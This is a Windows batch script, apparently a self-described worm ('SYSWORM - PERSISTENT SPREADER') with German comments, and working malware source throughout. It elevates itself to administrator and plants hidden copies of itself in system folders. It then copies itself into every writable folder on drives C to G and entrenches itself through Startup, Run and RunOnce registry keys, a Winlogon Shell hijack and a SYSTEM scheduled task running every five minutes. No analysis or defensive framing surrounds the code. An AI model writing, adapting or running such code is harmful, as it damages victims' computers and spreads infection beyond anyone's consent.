@echo off
title SYSWORM - PERSISTENT SPREADER
color 0A
setlocal enabledelayedexpansion

net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

set "SELF=%~f0"
set "SELFNAME=%~nx0"
set "LOG=%USERPROFILE%\_sysworm.log"
set "P1=%TEMP%\syswurm.cmd"
set "P2=%APPDATA%\syswurm.cmd"
set "P3=%ProgramData%\syswurm.cmd"

:: Mehrfachkopien an geschuetzten Orten -> ueberlebt Loeschversuche
copy /y "%SELF%" "%P1%" >nul 2>&1
copy /y "%SELF%" "%P2%" >nul 2>&1
copy /y "%SELF%" "%P3%" >nul 2>&1
attrib +h +s "%P2%" >nul 2>&1
attrib +h +s "%P3%" >nul 2>&1

echo [%TIME%] WORM START >> "%LOG%"

:: === SPREAD: alle beschreibbaren Ordner auf allen Laufwerken ===
set /a COUNT=0
for %%D in (C D E F G) do (
    if exist "%%D:\" (
        for /r "%%D:\" %%d in (.) do (
            if not exist "%%d\%SELFNAME%" (
                copy /y "%P1%" "%%d\%SELFNAME%" >nul 2>&1
                if not errorlevel 1 (
                    attrib +h "%%d\%SELFNAME%" >nul 2>&1
                    set /a COUNT+=1
                )
            )
        )
    )
)
echo [%TIME%] SPREAD: %COUNT% Ordner >> "%LOG%"

:: === PERSISTENCE (4 unabhaengige Wege) ===
set "SU=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
copy /y "%P1%" "%SU%\syswurm.cmd" >nul 2>&1

reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "SysWorm" /t REG_SZ /d "%P3%" /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" /v "SysWormOnce" /t REG_SZ /d "%P3%" /f >nul 2>&1
reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "SysWormU" /t REG_SZ /d "%P2%" /f >nul 2>&1

:: Winlogon-Shell haengt den Wurm an explorer.exe an
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Shell" /t REG_SZ /d "explorer.exe,%P3%" /f >nul 2>&1

:: Scheduled Task alle 5 Minuten
schtasks /create /tn "SysWorm" /tr "\"%P3%\"" /sc minute /mo 5 /ru SYSTEM /rl HIGHEST /f >nul 2>&1

echo [%TIME%] PERSISTENCE GESETZT >> "%LOG%"
echo Fertig. Kopien: %P1% ^| %P2% ^| %P3%
timeout /t 3 >nul